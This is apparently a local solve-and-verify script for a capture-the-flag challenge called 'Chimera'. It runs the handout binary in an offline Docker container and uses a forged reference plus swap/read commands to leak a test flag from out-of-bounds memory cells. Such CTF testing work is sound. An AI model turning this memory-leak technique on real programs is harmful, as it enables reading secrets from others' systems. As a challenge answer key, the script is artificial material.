#!/usr/bin/env bash
# Chimera — local end-to-end re-production of the forged-REF leak.
# Runs the handout binary in an amd64 container with a known FLAG, drives the
# console protocol, and checks cells[1024..1032) against that FLAG.
set -euo pipefail
cd "$(dirname "$0")"

FLAG='LISATHON{local_test_flag_1234567890_abcdefghijklmnopqrstuvwxyz}'
IMG=${IMG:-fission-qa-clang18:noble}

FLAG="$FLAG" IMG="$IMG" python3 - <<'PY'
import os, struct, subprocess

flag = os.environ["FLAG"].encode()
img = os.environ["IMG"]
p = subprocess.Popen(
    ["docker", "run", "--rm", "-i", "--platform", "linux/amd64", "--network", "none",
     "-e", "FLAG=" + flag.decode(), "-v", "./files/chimera:/w:ro", img, "/w/chimera"],
    stdin=subprocess.PIPE, stdout=subprocess.PIPE)

def line():
    return p.stdout.readline().decode().rstrip("\n")

def cmd(t):
    p.stdin.write((t + "\n").encode()); p.stdin.flush()
    return line()

for _ in range(9):
    line()
assert cmd("ref 0 0") == "ok"
raw = b""
for i in range(1024, 1032):
    assert cmd("int 3 %d" % i) == "ok"
    assert cmd("swap 0 3") == "ok"
    r = cmd("read 0")
    raw += struct.pack("<q", int(r[5:]))
cmd("quit"); p.wait()

got = raw.split(b"\x00")[0]
assert got == flag, (got, flag)
print("PASS: leaked", got.decode())
PY
